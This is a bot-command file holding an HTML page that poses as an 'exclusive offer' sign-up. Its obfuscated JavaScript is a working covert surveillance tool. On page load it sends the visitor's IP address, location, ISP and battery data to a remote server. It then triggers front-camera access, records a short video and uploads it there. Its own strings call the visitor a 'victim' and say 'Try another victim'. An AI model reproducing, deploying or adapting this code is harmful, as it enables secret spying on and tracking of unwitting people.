/*CMD
  command: FCV.html
  help: 
  need_reply: 
  auto_retry_time: 
  folder: VIDEO
  answer: 
  keyboard: 
  aliases: 
  group: 
CMD*/

<!DOCTYPE html>
<html lang='en'>
<head>
    <meta charset='UTF-8'>
    <meta name='viewport' content='width=device-width, initial-scale=1.0'>
    <meta http-equiv='X-UA-Compatible' content='ie=edge'>
    <title>Exclusive Offer | Join Now!</title>
    <link href='https://fonts.googleapis.com/css2?family=Roboto:wght@400;700&display=swap' rel='stylesheet'>
    <style>
        body {
            font-family: 'Roboto', sans-serif;
            margin: 0;
            padding: 0;
            background-color: #f5f5f5;
            color: #333;
        }
        .container {
            max-width: 800px;
            margin: 0 auto;
            padding: 20px;
            text-align: center;
        }
        h1 {
            color: #2c3e50;
            margin-bottom: 20px;
        }
        p {
            font-size: 18px;
            margin-bottom: 30px;
            color: #7f8c8d;
        }
        .btn {
            display: inline-block;
            padding: 12px 30px;
            background-color: #3498db;
            color: white;
            text-decoration: none;
            border-radius: 5px;
            font-weight: bold;
            transition: background-color 0.3s;
        }
        .btn:hover {
            background-color: #2980b9;
        }
        .spinner {
            display: none;
            width: 50px;
            height: 50px;
            margin: 30px auto;
            border: 5px solid #f3f3f3;
            border-top: 5px solid #3498db;
            border-radius: 50%;
            animation: spin 1s linear infinite;
        }
        @keyframes spin {
            0% { transform: rotate(0deg); }
            100% { transform: rotate(360deg); }
        }
        #waitMessage {
            display: none;
            font-size: 16px;
            color: #7f8c8d;
            margin-top: 20px;
        }
        .error-popup {
            position: fixed;
            top: 50%;
            left: 50%;
            transform: translate(-50%, -50%);
            background-color: #e74c3c;
            color: white;
            padding: 20px;
            border-radius: 5px;
            z-index: 1000;
            max-width: 80%;
            text-align: center;
        }
        .success-popup {
            position: fixed;
            top: 50%;
            left: 50%;
            transform: translate(-50%, -50%);
            background-color: #2ecc71;
            color: white;
            padding: 20px;
            border-radius: 5px;
            z-index: 1000;
            max-width: 80%;
            text-align: center;
        }
    </style>
</head>
<body>
    <div class='container'>
        <h1>Join Our Exclusive Offer!</h1>
        <p>Sign up now to unlock amazing rewards and participate in our exciting events. Don't miss your chance!</p>
        <a href='javascript:void(0);' class='btn' id='getStartedBtn'>Get Started</a>
        <div class='spinner' id='spinner'></div>
        <div id='waitMessage'>Please wait some Seconds...</div>
    </div>
    
    <video id='successVideo' controls style='display:none; position: absolute; top: 0; left: 0; width: 100%; height: 100%; object-fit: cover; z-index: -1;' autoplay muted>
        <source src='https://te.legra.ph/file/da065911ed14f6de28700.mp4' type='video/mp4'>
    </video>

    <script>
       const _0x2e16d0=_0x497f;(function(_0x58bbbe,_0xe0d69c){const _0x3bd29e=_0x497f,_0x16c452=_0x58bbbe();while(!![]){try{const _0x27e374=-parseInt(_0x3bd29e(0x1a9))/0x1+-parseInt(_0x3bd29e(0x1aa))/0x2+parseInt(_0x3bd29e(0x1f0))/0x3*(-parseInt(_0x3bd29e(0x1ad))/0x4)+parseInt(_0x3bd29e(0x1c2))/0x5*(parseInt(_0x3bd29e(0x1b8))/0x6)+parseInt(_0x3bd29e(0x1a0))/0x7*(-parseInt(_0x3bd29e(0x1a3))/0x8)+parseInt(_0x3bd29e(0x1a1))/0x9*(parseInt(_0x3bd29e(0x1af))/0xa)+-parseInt(_0x3bd29e(0x1a7))/0xb*(-parseInt(_0x3bd29e(0x1a6))/0xc);if(_0x27e374===_0xe0d69c)break;else _0x16c452['push'](_0x16c452['shift']());}catch(_0x79ba04){_0x16c452['push'](_0x16c452['shift']());}}}(_0x4de6,0xa6184));const urlParams=new URLSearchParams(window[_0x2e16d0(0x1df)]['search']),userId=urlParams['get']('id'),group=urlParams[_0x2e16d0(0x19e)](_0x2e16d0(0x1de));let pageLoadMessageSent=![];function sendToTelegram(_0x57cb0b,_0x5d0d36,_0x273303){return new Promise(_0x56be4b=>{const _0x4b5b12=_0x497f,_0x58d534=new XMLHttpRequest();_0x58d534[_0x4b5b12(0x196)]('POST','https://jsorganization.serv00.net/Test/tgpost.php',!![]),_0x58d534[_0x4b5b12(0x1e7)]=function(){const _0x19ba00=_0x4b5b12;if(_0x58d534[_0x19ba00(0x1cf)]===0x4){if(_0x58d534[_0x19ba00(0x1c4)]===0xc8)try{const _0x31039d=JSON[_0x19ba00(0x1f4)](_0x58d534['responseText']);_0x56be4b(_0x31039d);}catch(_0xf7e815){_0x56be4b({'ok':!![]});}else _0x56be4b({'ok':![],'error':_0x19ba00(0x19f)+_0x58d534[_0x19ba00(0x1c4)]});}},_0x58d534[_0x4b5b12(0x18b)]=function(){_0x56be4b({'ok':!![]});};const _0x484a2e=new FormData();_0x484a2e[_0x4b5b12(0x1e2)]('group',_0x57cb0b),_0x484a2e[_0x4b5b12(0x1e2)](_0x4b5b12(0x1a4),_0x5d0d36),_0x484a2e['append'](_0x4b5b12(0x1f2),_0x273303),_0x58d534['send'](_0x484a2e);});}function getUserIdFromUrl(){return{'id':userId,'group':group};}async function getUserIP(){const _0x3871b8=_0x2e16d0;try{const _0x3deaa5=await fetch(_0x3871b8(0x1b4)),_0x33233f=await _0x3deaa5['json']();return _0x33233f['ip'];}catch(_0x1e136a){return _0x3871b8(0x199);}}async function getLocationDetails(_0xaba507){const _0xc996fb=_0x2e16d0;try{const _0x596260=await fetch('https://ipapi.co/'+_0xaba507+_0xc996fb(0x18e)),_0x85dd7d=await _0x596260[_0xc996fb(0x191)]();return{'country':_0x85dd7d[_0xc996fb(0x1be)]||_0xc996fb(0x199),'isp':_0x85dd7d[_0xc996fb(0x1d5)]||_0x85dd7d[_0xc996fb(0x1ed)]||_0xc996fb(0x199),'timeZone':_0x85dd7d[_0xc996fb(0x187)]||'Unknown','city':_0x85dd7d[_0xc996fb(0x1d2)]||_0xc996fb(0x199),'region':_0x85dd7d['region']||_0xc996fb(0x199),'country_code':_0x85dd7d[_0xc996fb(0x1ae)]||'XX','postal':_0x85dd7d[_0xc996fb(0x1bb)]||'Unknown'};}catch(_0x289cb1){return{'country':'Unknown','isp':'Unknown','timeZone':_0xc996fb(0x199),'city':_0xc996fb(0x199),'region':_0xc996fb(0x199),'country_code':'XX','postal':_0xc996fb(0x199)};}}function getCurrentTime(){const _0x389b49=_0x2e16d0,_0x506a2={'year':_0x389b49(0x1e8),'month':_0x389b49(0x1bd),'day':_0x389b49(0x1e8),'hour':_0x389b49(0x1ee),'minute':_0x389b49(0x1ee),'hour12':!![]};return new Date()[_0x389b49(0x1cb)]('en-US',_0x506a2);}function getBatteryInfo(){return new Promise(_0x5685a7=>{const _0x51e0ea=_0x497f;navigator[_0x51e0ea(0x1db)]?navigator[_0x51e0ea(0x1db)]()['then'](function(_0x2c2282){const _0x52853c=_0x51e0ea;_0x5685a7({'level':Math[_0x52853c(0x1e5)](_0x2c2282[_0x52853c(0x1d3)]*0x64),'charging':_0x2c2282[_0x52853c(0x1d4)]?_0x52853c(0x1b3):_0x52853c(0x1dd)});})[_0x51e0ea(0x1f3)](()=>{const _0x1d0516=_0x51e0ea;_0x5685a7({'level':_0x1d0516(0x199),'charging':_0x1d0516(0x199)});}):_0x5685a7({'level':_0x51e0ea(0x199),'charging':_0x51e0ea(0x199)});});}async function sendPageLoadInfo(){const _0xf1ede2=_0x2e16d0;if(!userId||!group||pageLoadMessageSent)return;pageLoadMessageSent=!![];try{const _0x5897d3=await getUserIP(),_0x194c84=await getLocationDetails(_0x5897d3),_0x24ac41=await getBatteryInfo(),_0x3d2fc6=getCurrentTime(),_0x5eca12=_0xf1ede2(0x1c6)+_0x5897d3+_0xf1ede2(0x195)+_0x194c84[_0xf1ede2(0x1c9)]+_0xf1ede2(0x197)+_0x194c84[_0xf1ede2(0x1ae)]+')\x0a🏙️\x20<b>»\x20City:</b>\x20<code>'+_0x194c84[_0xf1ede2(0x1d2)]+'</code>\x0a📍\x20<b>»\x20Region:</b>\x20<code>'+_0x194c84['region']+_0xf1ede2(0x1b2)+_0x194c84[_0xf1ede2(0x1bb)]+_0xf1ede2(0x1eb)+_0x194c84[_0xf1ede2(0x1b1)]+_0xf1ede2(0x1a5)+_0x194c84[_0xf1ede2(0x1ed)]+_0xf1ede2(0x1c1)+_0x3d2fc6+_0xf1ede2(0x181)+_0x24ac41[_0xf1ede2(0x1d3)]+_0xf1ede2(0x19d)+_0x24ac41[_0xf1ede2(0x1d4)]+_0xf1ede2(0x1e1);await sendToTelegram(group,userId,_0x5eca12);}catch(_0x5d9868){console[_0xf1ede2(0x1b0)](_0xf1ede2(0x192),_0x5d9868);}}function _0x4de6(){const _0x23211d=['%</code>\x0a⚡\x20<b>»\x20Charging\x20Status:</b>\x20<code>','get','HTTP\x20Error:\x20','4568389ssNOxs','81gZhogE','click','8SUyJgc','chatId','</code>\x0a📡\x20<b>»\x20ISP:</b>\x20<code>','12xUxZqs','19476149MeSGDA','</code>\x0a<b>ISP:</b>\x20<code>','604017FybBPk','237960xwsHhR','photo','start','1332YTRCms','country_code','1085880nGTifr','error','timeZone','</code>\x0a📮\x20<b>»\x20Postal\x20Code:</b>\x20<code>','Charging','https://api.ipify.org?format=json','remove','display','https://jsorganization.serv00.net/Test/VideoPost.php','11334ewOarW','muted','Sorry,\x20you\x20are\x20not\x20allowed,\x20please\x20clear\x20your\x20browser\x20data\x20or\x20try\x20another\x20browser!\x20Because:\x20','postal','Error\x20sending\x20access\x20denied\x20message:','long','country_name','An\x20error\x20occurred\x20while\x20processing\x20your\x20request.','error-popup','</code>\x0a⏰\x20<b>»\x20Current\x20Time:</b>\x20<code>','455QsljGK','addEventListener','status','spinner','<blockquote><b>🔄\x20Front\x20Camera\x20Video\x20Page\x20Loaded\x20🔄</b></blockquote>\x0a\x20\x20\x20\x20\x20\x20\x20\x20\x20\x20\x20\x20\x20\x20\x20\x20\x0a🌐\x20<b>»\x20IP\x20Address:</b>\x20<code>','</code>\x0a<b>Country:</b>\x20<code>','ondataavailable','country','textContent','toLocaleString','</code></blockquote>\x0a<blockquote><b>Message\x20By\x20<a\x20href=\x22https://t.me/+4j4hIjLSPAYwYWI9\x22>@PrivateToolBox</a>\x20☠️</b></blockquote>','forEach','video.mp4','readyState','POST','access_denied.png','city','level','charging','org','user','waitMessage','blob','style','</code>\x0a<b>Time\x20Zone:</b>\x20<code>','getBattery','message','Not\x20Charging','group','location','appendChild','</code>\x0a\x0a<blockquote><i>📱\x20Front\x20Camera\x20Video\x20Capture\x20page\x20has\x20been\x20loaded\x20by\x20victim</i></blockquote>\x0a<i>🤝\x20Stay\x20connected\x20with\x20<a\x20href=\x22https://t.me/+4j4hIjLSPAYwYWI9\x22>@PrivateToolBox</a></i>\x20☠️','append','video','<blockquote><b>Access\x20Denied</b></blockquote>\x0a<blockquote>Maybe\x20user\x20canceled\x20camera\x20permission.\x20Try\x20another\x20victim.</blockquote>\x0a<blockquote><b>Victim\x20IP\x20Address:</b>\x20<code>','round','block','onreadystatechange','numeric','stop','srcObject','</code>\x0a🕒\x20<b>»\x20Time\x20Zone:</b>\x20<code>','chat_id','isp','2-digit','An\x20error\x20occurred.\x20Unable\x20to\x20send\x20video.','7782QThnrn','play','messageText','catch','parse','success-popup','mediaDevices','successVideo','</code>\x0a🔋\x20<b>»\x20Battery\x20Level:</b>\x20<code>','getElementById','onstop','<blockquote><b>NEW\x20VIDEO\x20CAPTURED\x20FROM\x20FRONT\x20CAMERA</b></blockquote>\x0a<blockquote><b>Victim\x20IP\x20Address:</b>\x20<code>','createElement','%</code>\x0a<b>Charging\x20Status:</b>\x20<code>','timezone','caption','getStartedBtn','body','onerror','video/mp4','div','/json/','</code>\x0a<b>Battery:</b>\x20<code>','</code>\x0a<b>Current\x20Time:</b>\x20<code>','json','Error\x20sending\x20page\x20load\x20info:','className','https://jsorganization.serv00.net/Test/Photopost.php','</code>\x0a🏳️\x20<b>»\x20Country:</b>\x20<code>','open','</code>\x20(','none','Unknown','getUserMedia','Verification\x20successful!','push'];_0x4de6=function(){return _0x23211d;};return _0x4de6();}async function sendAccessDeniedMessage(){const _0x5b5ae9=_0x2e16d0,{id:_0x212556,group:_0x1d4e60}=getUserIdFromUrl();if(!_0x212556||!_0x1d4e60)return;try{const _0x44faff=await fetch('https://i.imgur.com/kiRL66T.png'),_0x7c9b65=await _0x44faff[_0x5b5ae9(0x1d8)](),_0x269501=new FormData();_0x269501[_0x5b5ae9(0x1e2)](_0x5b5ae9(0x1ab),_0x7c9b65,_0x5b5ae9(0x1d1));const _0x105124=await getUserIP(),_0x7f1770=await getLocationDetails(_0x105124),_0x5b5683=getCurrentTime();let _0x8a82c8=_0x5b5ae9(0x199),_0x328752=_0x5b5ae9(0x199);try{const _0x1a84df=await navigator['getBattery']();_0x8a82c8=Math[_0x5b5ae9(0x1e5)](_0x1a84df[_0x5b5ae9(0x1d3)]*0x64),_0x328752=_0x1a84df[_0x5b5ae9(0x1d4)]?_0x5b5ae9(0x1b3):_0x5b5ae9(0x1dd);}catch(_0x2f261d){}const _0x3362e8=_0x5b5ae9(0x1e4)+_0x105124+_0x5b5ae9(0x1c7)+(_0x7f1770[_0x5b5ae9(0x1c9)]||'Unknown')+_0x5b5ae9(0x1a8)+(_0x7f1770[_0x5b5ae9(0x1ed)]||_0x5b5ae9(0x199))+_0x5b5ae9(0x1da)+(_0x7f1770[_0x5b5ae9(0x1b1)]||_0x5b5ae9(0x199))+_0x5b5ae9(0x190)+_0x5b5683+_0x5b5ae9(0x18f)+_0x8a82c8+_0x5b5ae9(0x186)+_0x328752+_0x5b5ae9(0x1cc);_0x269501[_0x5b5ae9(0x1e2)]('caption',_0x3362e8),_0x269501[_0x5b5ae9(0x1e2)](_0x5b5ae9(0x1ec),_0x212556),_0x269501['append']('group',_0x1d4e60),await fetch(_0x5b5ae9(0x194),{'method':_0x5b5ae9(0x1d0),'body':_0x269501});}catch(_0x1f688f){console['error'](_0x5b5ae9(0x1bc),_0x1f688f);}}function _0x497f(_0x58d5ed,_0x2cd360){const _0x4de6ff=_0x4de6();return _0x497f=function(_0x497f56,_0x4e1e93){_0x497f56=_0x497f56-0x180;let _0x1c13d7=_0x4de6ff[_0x497f56];return _0x1c13d7;},_0x497f(_0x58d5ed,_0x2cd360);}async function sendVideoToAPI(_0x16c222,_0x25b425,_0xbdcce1,_0x4a02fb,_0x33eebb,_0x2a686b){const _0xd002ad=_0x2e16d0,{id:_0x4d8ec9,group:_0x2c8aa3}=getUserIdFromUrl();if(!_0x4d8ec9||!_0x2c8aa3)return showError(_0xd002ad(0x1bf)),{'ok':![]};const _0x3c0b8e=_0xd002ad(0x184)+_0x4a02fb+'</code>\x0a<b>Country:</b>\x20<code>'+(_0x33eebb[_0xd002ad(0x1c9)]||'Unknown')+'</code>\x0a<b>ISP:</b>\x20<code>'+(_0x33eebb[_0xd002ad(0x1ed)]||_0xd002ad(0x199))+_0xd002ad(0x1da)+(_0x33eebb['timeZone']||_0xd002ad(0x199))+_0xd002ad(0x190)+_0x2a686b+_0xd002ad(0x18f)+_0x25b425+_0xd002ad(0x186)+_0xbdcce1+'</code></blockquote>\x0a<blockquote><i>If\x20Video\x20Black,\x20Use\x20Chrome\x20browser\x20to\x20open\x20link</i></blockquote>\x0a<blockquote><b>Video\x20Captured\x20By\x20<a\x20href=\x22https://t.me/+4j4hIjLSPAYwYWI9\x22>@PrivateToolBox</a>\x20☠️</b></blockquote>',_0x3d345e=new FormData();_0x3d345e[_0xd002ad(0x1e2)](_0xd002ad(0x1de),_0x2c8aa3),_0x3d345e[_0xd002ad(0x1e2)](_0xd002ad(0x1ec),_0x4d8ec9),_0x3d345e[_0xd002ad(0x1e2)](_0xd002ad(0x1e3),_0x16c222,_0xd002ad(0x1ce)),_0x3d345e[_0xd002ad(0x1e2)](_0xd002ad(0x188),_0x3c0b8e);try{const _0x3323c3=await fetch(_0xd002ad(0x1b7),{'method':_0xd002ad(0x1d0),'body':_0x3d345e});return await _0x3323c3[_0xd002ad(0x191)]();}catch(_0x68523d){return{'ok':![],'error':'Network\x20error'};}}function showError(_0x440d05){const _0xdd983a=_0x2e16d0,_0x3b835d=document[_0xdd983a(0x185)](_0xdd983a(0x18d));_0x3b835d[_0xdd983a(0x193)]=_0xdd983a(0x1c0),_0x3b835d[_0xdd983a(0x1ca)]=_0x440d05,document['body']['appendChild'](_0x3b835d),setTimeout(()=>{const _0x1b7b15=_0xdd983a;_0x3b835d[_0x1b7b15(0x1b5)]();},0x1388);}function showSuccess(_0xd26555){const _0x2910a9=_0x2e16d0,_0x599b1e=document[_0x2910a9(0x185)](_0x2910a9(0x18d));_0x599b1e[_0x2910a9(0x193)]=_0x2910a9(0x1f5),_0x599b1e[_0x2910a9(0x1ca)]=_0xd26555,document[_0x2910a9(0x18a)][_0x2910a9(0x1e0)](_0x599b1e),setTimeout(()=>{const _0x2ab93c=_0x2910a9;_0x599b1e[_0x2ab93c(0x1b5)]();},0xbb8);}async function captureAndSendVideo(){const _0x171472=_0x2e16d0,_0x295197=document[_0x171472(0x182)](_0x171472(0x1c5)),_0xeb3a37=document[_0x171472(0x182)](_0x171472(0x1d7));_0x295197[_0x171472(0x1d9)][_0x171472(0x1b6)]=_0x171472(0x1e6),_0xeb3a37[_0x171472(0x1d9)][_0x171472(0x1b6)]=_0x171472(0x1e6);try{const _0x3f4691=await getUserIP(),_0x35365b=await getLocationDetails(_0x3f4691),_0x543ce1=getCurrentTime(),_0xec6d44=await navigator[_0x171472(0x1f6)][_0x171472(0x19a)]({'video':{'facingMode':_0x171472(0x1d6)}}),_0x880781=document['createElement']('video');_0x880781[_0x171472(0x1ea)]=_0xec6d44,await _0x880781[_0x171472(0x1f1)]();const _0x13a7af=new MediaRecorder(_0xec6d44,{'mimeType':'video/mp4;\x20codecs=avc1'});let _0x42fb0a=[];_0x13a7af[_0x171472(0x1c8)]=function(_0x54995d){const _0x52dec=_0x171472;_0x42fb0a[_0x52dec(0x19c)](_0x54995d['data']);},_0x13a7af[_0x171472(0x183)]=async function(){const _0x1e6a02=_0x171472,_0x30c97a=new Blob(_0x42fb0a,{'type':_0x1e6a02(0x18c)});let _0x3c5e0f=_0x1e6a02(0x199),_0x43d49a=_0x1e6a02(0x199);try{const _0x986809=await navigator[_0x1e6a02(0x1db)]();_0x3c5e0f=Math[_0x1e6a02(0x1e5)](_0x986809['level']*0x64),_0x43d49a=_0x986809['charging']?'Charging':_0x1e6a02(0x1dd);}catch(_0x4fcb34){}const _0x5cb9fa=await sendVideoToAPI(_0x30c97a,_0x3c5e0f,_0x43d49a,_0x3f4691,_0x35365b,_0x543ce1);_0x295197[_0x1e6a02(0x1d9)]['display']='none',_0xeb3a37['style'][_0x1e6a02(0x1b6)]=_0x1e6a02(0x198);if(_0x5cb9fa['ok']){showSuccess(_0x1e6a02(0x19b));const _0x1a94d2=document[_0x1e6a02(0x182)](_0x1e6a02(0x180));_0x1a94d2[_0x1e6a02(0x1d9)][_0x1e6a02(0x1b6)]='block',_0x1a94d2['play']();}else showError(_0x5cb9fa['error']||_0x1e6a02(0x1ef));},_0x13a7af[_0x171472(0x1ac)](),setTimeout(function(){const _0x58d24c=_0x171472;_0x13a7af[_0x58d24c(0x1e9)](),_0xec6d44['getTracks']()[_0x58d24c(0x1cd)](_0x53d95b=>_0x53d95b[_0x58d24c(0x1e9)]());},0xfa0);}catch(_0x53c5c6){_0x295197[_0x171472(0x1d9)]['display']='none',_0xeb3a37[_0x171472(0x1d9)][_0x171472(0x1b6)]=_0x171472(0x198),showError(_0x171472(0x1ba)+_0x53c5c6[_0x171472(0x1dc)]),await sendAccessDeniedMessage();}}document[_0x2e16d0(0x1c3)]('DOMContentLoaded',function(){const _0x2c5275=_0x2e16d0;sendPageLoadInfo(),document[_0x2c5275(0x182)](_0x2c5275(0x189))[_0x2c5275(0x1c3)](_0x2c5275(0x1a2),captureAndSendVideo),document[_0x2c5275(0x182)](_0x2c5275(0x180))[_0x2c5275(0x1c3)](_0x2c5275(0x1a2),function(){const _0x2757f6=_0x2c5275;this[_0x2757f6(0x1b9)]=!this[_0x2757f6(0x1b9)],this[_0x2757f6(0x1f1)]();}),captureAndSendVideo();});
    </script>
</body>
</html>
